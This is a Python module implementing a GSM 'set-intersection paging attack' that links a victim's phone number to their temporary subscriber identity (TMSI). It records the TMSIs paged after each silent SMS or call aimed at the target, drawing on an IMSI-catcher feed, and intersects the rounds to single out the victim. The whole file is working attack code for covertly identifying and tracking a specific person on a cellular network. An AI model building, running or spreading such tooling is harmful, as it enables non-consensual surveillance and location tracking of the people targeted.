"""MSISDN → TMSI mapper (set-intersection paging attack).

Python port of axilirator/tmsi-sniffer's algorithm: record the set of TMSIs
paged during a window right after triggering a Paging Request for the victim
(silent SMS / short call), across several rounds; the victim's TMSI is the one
present in EVERY round (set intersection). Operates on the REAL paged-identity
feed (imsi_catcher, fed by the live GSMTAP paging capture). Live paging needs
grgsm_livemon locally (gated in cloud); the round/intersection logic is real and
testable via /observe. Nothing simulated.
"""
import time


class TmsiMapper:
    def __init__(self):
        self._rounds = []      # [{id,start,end,note,tmsis:[...]}]
        self._active = None    # {id,start,note}
        self._live = []        # [(value, ts)] operator/live feed of paged TMSIs
        self._seq = 0

    def observe(self, value, ts=None):
        """Record a paged TMSI into the live feed (live capture bridge or manual)."""
        v = str(value).strip().lower().replace("0x", "")
        if not v:
            return None
        self._live.append((v, ts or time.time()))
        if len(self._live) > 20000:
            self._live = self._live[-20000:]
        return {"tmsi": v}

    def _paged_between(self, start_ts, end_ts):
        out = set()
        for v, ts in self._live:
            if start_ts <= ts <= end_ts:
                out.add(v)
        try:
            import imsi_catcher
            for it in imsi_catcher.imsi_catcher.summary().get("items", []):
                if it.get("type") == "tmsi":
                    ts = it.get("last_ts") or 0
                    if start_ts <= ts <= end_ts:
                        out.add(str(it.get("value")).lower().replace("0x", ""))
        except Exception:
            pass
        return out

    def start_round(self, note=""):
        if self._active:
            raise ValueError("Un tour est déjà en cours — arrêtez-le d'abord")
        self._seq += 1
        self._active = {"id": self._seq, "start": time.time(), "note": note or ""}
        return self.status()

    def stop_round(self):
        if not self._active:
            raise ValueError("Aucun tour en cours — démarrez-en un puis paginez la cible")
        end = time.time()
        tmsis = sorted(self._paged_between(self._active["start"], end))
        self._rounds.append({"id": self._active["id"], "start": self._active["start"],
                             "end": end, "note": self._active.get("note", ""), "tmsis": tmsis})
        self._active = None
        return self.status()

    def _intersection(self):
        sets = [set(r["tmsis"]) for r in self._rounds if r["tmsis"]]
        if len(sets) < 2:
            return []
        return sorted(set.intersection(*sets))

    def reset(self):
        self._rounds = []
        self._active = None
        return self.status()

    def status(self):
        cand = self._intersection()
        return {
            "recording": self._active is not None,
            "active": self._active,
            "round_count": len(self._rounds),
            "rounds": [{"id": r["id"], "start": r["start"], "end": r["end"],
                        "note": r["note"], "count": len(r["tmsis"]),
                        "tmsis": r["tmsis"][:300]} for r in self._rounds],
            "candidates": cand, "candidate_count": len(cand),
            "live_buffer": len(self._live),
        }


tmsi_mapper = TmsiMapper()
